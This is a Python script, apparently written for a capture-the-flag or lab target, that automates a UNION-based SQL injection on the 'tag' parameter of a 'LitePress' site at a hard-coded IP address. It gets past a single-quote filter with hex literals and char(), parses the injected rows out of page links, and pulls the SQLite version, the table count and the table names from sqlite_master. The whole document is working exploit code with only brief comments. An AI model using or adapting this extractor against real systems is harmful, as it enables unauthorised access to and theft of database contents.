# -*- coding: utf-8 -*-
"""LitePress tag-page UNION SQLi extractor. Single quotes are filtered -> use hex/char()."""
import re, html, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})
# and 1=2 kills original rows; the union row is the only one left.
# col1 -> href /?p=<v>, col2 -> title


def union(payload, suffix=""):
    tag = "and 1=2 union select %s,0x4D4B,3,4,5,6%s-- -" % (payload, suffix)
    r = S.get(BASE + "/", params={"tag": tag}, timeout=40)
    b = r.text
    if "Fatal error" in b:
        m = re.search(r"General error: (.*?) in /app", b, re.S)
        return ("ERR", " ".join(m.group(1).split()) if m else "unknown")
    rows = []
    for m in re.finditer(r'<a href="/\?p=([^"]*)"[^>]*>(.*?)</a>', b, re.S):
        rows.append((html.unescape(m.group(1)),
                     html.unescape(re.sub(r"<[^>]+>", "", m.group(2))).strip()))
    return ("OK", rows)


def scalar(expr, off=None):
    extra = "" if off is None else " limit 1 offset %d" % off
    st, rows = union(expr, extra)
    if st == "ERR":
        return "<ERR:%s>" % rows
    return rows[0][0] if rows else "<none>"


def blob(expr):
    """Read a text expression as hex, since titles may mangle bytes."""
    return scalar("hex(%s)" % expr)


if __name__ == "__main__":
    print("version   :", scalar("sqlite_version()"))
    print("master cnt:", scalar("(select count(*) from sqlite_master)"))
    print("tables    :", blob("(select group_concat(name,char(44)) from sqlite_master where type=0x7461626c65)")[:400])
